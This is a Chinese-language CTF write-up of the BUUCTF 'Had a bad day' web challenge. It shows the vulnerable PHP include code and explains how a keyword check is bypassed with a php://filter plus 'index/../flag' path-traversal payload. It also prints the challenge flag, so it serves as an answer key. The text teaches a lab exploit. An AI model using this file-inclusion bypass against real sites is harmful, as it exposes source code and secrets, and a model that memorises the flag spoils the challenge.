# [BSidesCF 2020] Had a bad day · 关键词命中 + 目录穿越

- 日期：2026-11-12（连刷 20 题 · 第 6 题）
- 方向：Web / 文件包含 LFI（BUUCTF）
- 结果：`accepted=true`，1 分，attempt=1
- flag：`CTF2{f5825214-9bef-4c2d-95be-547f37332f61}`

## 信号

首页两个按钮 `woofers` / `meowers`，`?category=woofers` 正常显示 `Woof! Woof!`。用 `php://filter/.../resource=index` 读出源码：

```php
$file = $_GET['category'];
if(strpos($file,"woofers")!==false || strpos($file,"meowers")!==false || strpos($file,"index")){
    include($file . '.php');
} else { echo "Sorry, we currently only support woofers and meowers."; }
```

## 假设与排序

- **H1**：关键词检测的是**字符串**，include 的是**路径**，两者可以分开满足 → 用 `index/../flag` 同时命中 `index` 和指向 `flag`。
- H2：直接 `?category=flag` → 2749 字节固定错误页（被关键词挡），不是"文件不存在"。
- H3：`php://filter` 被关键词挡 → `resource=index/../flag` 里含 `index`，可用。

## 验证

```
?category=php://filter/convert.base64-encode/resource=index/../flag
-> base64 解码得 CTF2{f5825214-9bef-4c2d-95be-547f37332f61}
```

同法 `woofers/../flag` 也成立（三个关键词任选其一）。

## 突破口

后缀 `.php` 是代码拼上去的，`index/../flag` 规范化后是 `flag`，`.php` 补在**末尾**正好指向 `flag.php`。检测词与路径解耦，是这个绕过成立的全部原因。

## 陷阱

- `../flag`、`/flag`、`flag`、`flag.php` 四种都返回同一个 2749 字节错误页——容易误判"路径不对"，其实是被关键词条件挡住。
- 判断依据要用**响应大小**（2749 vs 2816）而不是肉眼文本。
